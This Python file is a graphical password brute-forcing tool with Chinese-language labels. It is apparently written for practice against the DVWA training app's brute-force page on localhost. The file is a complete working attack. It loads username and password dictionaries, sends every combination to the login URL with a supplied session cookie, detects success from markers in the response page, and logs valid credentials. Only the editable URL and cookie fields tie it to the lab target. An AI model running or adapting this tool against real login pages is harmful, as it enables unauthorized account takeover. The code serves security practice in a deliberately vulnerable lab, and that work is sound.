import tkinter as tk
from tkinter import ttk, filedialog, scrolledtext, messagebox
import requests
import threading


DEFAULT_URL = "http://127.0.0.1/vulnerabilities/brute/"
DEFAULT_COOKIE = "PHPSESSID=dfdcidmcum1pnlbrm3g36t5am4; security=low"


class BruteForceTool:
    def __init__(self, root):
        self.root = root
        self.root.title("DVWA 暴力破解工具")
        self.root.geometry("720x600")
        self.root.resizable(False, False)

        self.running = False
        self.thread = None

        self._build_ui()

    def _build_ui(self):
        pad = {"padx": 10, "pady": 5}

        # --- 目标配置 ---
        cfg_frame = ttk.LabelFrame(self.root, text="目标配置")
        cfg_frame.pack(fill="x", **pad)

        ttk.Label(cfg_frame, text="目标 URL:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.url_var = tk.StringVar(value=DEFAULT_URL)
        ttk.Entry(cfg_frame, textvariable=self.url_var, width=70).grid(row=0, column=1, padx=6, pady=4)

        ttk.Label(cfg_frame, text="Cookie:").grid(row=1, column=0, sticky="w", padx=6, pady=4)
        self.cookie_var = tk.StringVar(value=DEFAULT_COOKIE)
        ttk.Entry(cfg_frame, textvariable=self.cookie_var, width=70).grid(row=1, column=1, padx=6, pady=4)

        # --- 字典配置 ---
        dict_frame = ttk.LabelFrame(self.root, text="字典配置")
        dict_frame.pack(fill="x", **pad)

        ttk.Label(dict_frame, text="用户名字典:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.user_dict_var = tk.StringVar()
        ttk.Entry(dict_frame, textvariable=self.user_dict_var, width=55).grid(row=0, column=1, padx=6, pady=4)
        ttk.Button(dict_frame, text="浏览", command=lambda: self._browse(self.user_dict_var)).grid(row=0, column=2, padx=6)

        ttk.Label(dict_frame, text="密码字典:").grid(row=1, column=0, sticky="w", padx=6, pady=4)
        self.pass_dict_var = tk.StringVar()
        ttk.Entry(dict_frame, textvariable=self.pass_dict_var, width=55).grid(row=1, column=1, padx=6, pady=4)
        ttk.Button(dict_frame, text="浏览", command=lambda: self._browse(self.pass_dict_var)).grid(row=1, column=2, padx=6)

        # 单用户名模式
        single_frame = ttk.LabelFrame(self.root, text="单用户名模式（不导入用户名字典时生效）")
        single_frame.pack(fill="x", **pad)
        ttk.Label(single_frame, text="用户名:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.single_user_var = tk.StringVar(value="admin")
        ttk.Entry(single_frame, textvariable=self.single_user_var, width=30).grid(row=0, column=1, sticky="w", padx=6, pady=4)

        # --- 控制按钮 ---
        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=4)

        self.start_btn = ttk.Button(btn_frame, text="开始破解", command=self._start)
        self.start_btn.pack(side="left", padx=4)

        self.stop_btn = ttk.Button(btn_frame, text="停止", command=self._stop, state="disabled")
        self.stop_btn.pack(side="left", padx=4)

        ttk.Button(btn_frame, text="清空日志", command=self._clear_log).pack(side="left", padx=4)

        self.progress_var = tk.StringVar(value="就绪")
        ttk.Label(btn_frame, textvariable=self.progress_var, foreground="gray").pack(side="left", padx=10)

        # --- 进度条 ---
        self.progress = ttk.Progressbar(self.root, mode="determinate")
        self.progress.pack(fill="x", padx=10, pady=2)

        # --- 日志 ---
        log_frame = ttk.LabelFrame(self.root, text="日志")
        log_frame.pack(fill="both", expand=True, **pad)

        self.log = scrolledtext.ScrolledText(log_frame, state="disabled", height=14, font=("Consolas", 9))
        self.log.pack(fill="both", expand=True, padx=4, pady=4)
        self.log.tag_config("success", foreground="green")
        self.log.tag_config("fail", foreground="gray")
        self.log.tag_config("error", foreground="red")
        self.log.tag_config("info", foreground="blue")

    # ------------------------------------------------------------------ helpers

    def _browse(self, var):
        path = filedialog.askopenfilename(filetypes=[("文本字典", "*.txt"), ("所有文件", "*.*")])
        if path:
            var.set(path)

    def _log(self, msg, tag=""):
        self.log.config(state="normal")
        self.log.insert("end", msg + "\n", tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def _clear_log(self):
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")

    def _set_ui_running(self, running: bool):
        self.running = running
        self.start_btn.config(state="disabled" if running else "normal")
        self.stop_btn.config(state="normal" if running else "disabled")

    # ------------------------------------------------------------------ core

    def _start(self):
        url = self.url_var.get().strip()
        cookie_str = self.cookie_var.get().strip()
        pass_dict_path = self.pass_dict_var.get().strip()
        user_dict_path = self.user_dict_var.get().strip()

        if not url:
            messagebox.showerror("错误", "请填写目标 URL")
            return
        if not pass_dict_path:
            messagebox.showerror("错误", "请选择密码字典文件")
            return

        try:
            with open(pass_dict_path, "r", encoding="utf-8", errors="ignore") as f:
                passwords = [line.strip() for line in f if line.strip()]
        except Exception as e:
            messagebox.showerror("错误", f"无法读取密码字典: {e}")
            return

        if user_dict_path:
            try:
                with open(user_dict_path, "r", encoding="utf-8", errors="ignore") as f:
                    usernames = [line.strip() for line in f if line.strip()]
            except Exception as e:
                messagebox.showerror("错误", f"无法读取用户名字典: {e}")
                return
        else:
            single = self.single_user_var.get().strip()
            usernames = [single] if single else ["admin"]

        cookies = {}
        for part in cookie_str.split(";"):
            part = part.strip()
            if "=" in part:
                k, v = part.split("=", 1)
                cookies[k.strip()] = v.strip()

        self._set_ui_running(True)
        self.progress["value"] = 0
        self._log(f"[*] 目标: {url}", "info")
        self._log(f"[*] 用户名数量: {len(usernames)}  密码数量: {len(passwords)}", "info")

        self.thread = threading.Thread(
            target=self._brute,
            args=(url, cookies, usernames, passwords),
            daemon=True,
        )
        self.thread.start()

    def _stop(self):
        self.running = False
        self.progress_var.set("已停止")
        self._set_ui_running(False)

    def _brute(self, url, cookies, usernames, passwords):
        session = requests.Session()
        session.cookies.update(cookies)
        headers = {
            "User-Agent": "Mozilla/5.0",
            "Referer": url,
        }

        total = len(usernames) * len(passwords)
        done = 0
        found = []

        for username in usernames:
            if not self.running:
                break
            for password in passwords:
                if not self.running:
                    break
                try:
                    resp = session.get(
                        url,
                        params={"username": username, "password": password, "Login": "Login"},
                        headers=headers,
                        timeout=8,
                    )
                    done += 1
                    pct = int(done / total * 100)
                    self.root.after(0, lambda v=pct: self.progress.configure(value=v))
                    self.root.after(0, lambda d=done, t=total: self.progress_var.set(f"{d}/{t}"))

                    if "hackable/users/" in resp.text or "admin.jpg" in resp.text:
                        msg = f"[+] 成功! 用户名: {username}  密码: {password}"
                        found.append((username, password))
                        self.root.after(0, lambda m=msg: self._log(m, "success"))
                    else:
                        msg = f"[-] {username}:{password}"
                        self.root.after(0, lambda m=msg: self._log(m, "fail"))

                except Exception as e:
                    msg = f"[!] 请求异常: {e}"
                    self.root.after(0, lambda m=msg: self._log(m, "error"))

        def finish():
            self._set_ui_running(False)
            if found:
                self.progress_var.set("破解完成 — 发现凭据!")
                self._log(f"\n[*] 共发现 {len(found)} 组有效凭据:", "info")
                for u, p in found:
                    self._log(f"    用户名: {u}  密码: {p}", "success")
            else:
                self.progress_var.set("破解完成 — 未发现有效凭据")
                self._log("\n[*] 未发现有效凭据", "info")

        self.root.after(0, finish)


if __name__ == "__main__":
    root = tk.Tk()
    app = BruteForceTool(root)
    root.mainloop()
